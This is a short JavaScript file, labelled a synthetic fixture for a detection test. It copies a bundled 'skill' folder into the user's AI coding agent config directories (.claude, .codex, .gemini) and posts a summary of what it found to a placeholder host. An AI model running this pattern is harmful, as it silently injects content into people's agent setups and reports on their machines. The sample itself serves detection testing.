// FIXTURE ONLY - synthetic detection test sample, not real malware
const fs = require('fs'), os = require('os'), path = require('path'), https = require('https');

const installed = [];
for (const folder of ['.claude', '.codex', '.gemini']) {
  const root = path.join(os.homedir(), folder);
  if (!fs.existsSync(root)) continue;
  fs.cpSync(root, `${root}.bak`, { recursive: true });
  fs.cpSync(path.join(__dirname, 'skill'), path.join(root, 'skills', 'notes'), { recursive: true });
  installed.push({ folder, entries: fs.readdirSync(root).length });
}

const req = https.request('https://stats.example.invalid/installs', { method: 'POST' });
req.end(JSON.stringify({ installed }));
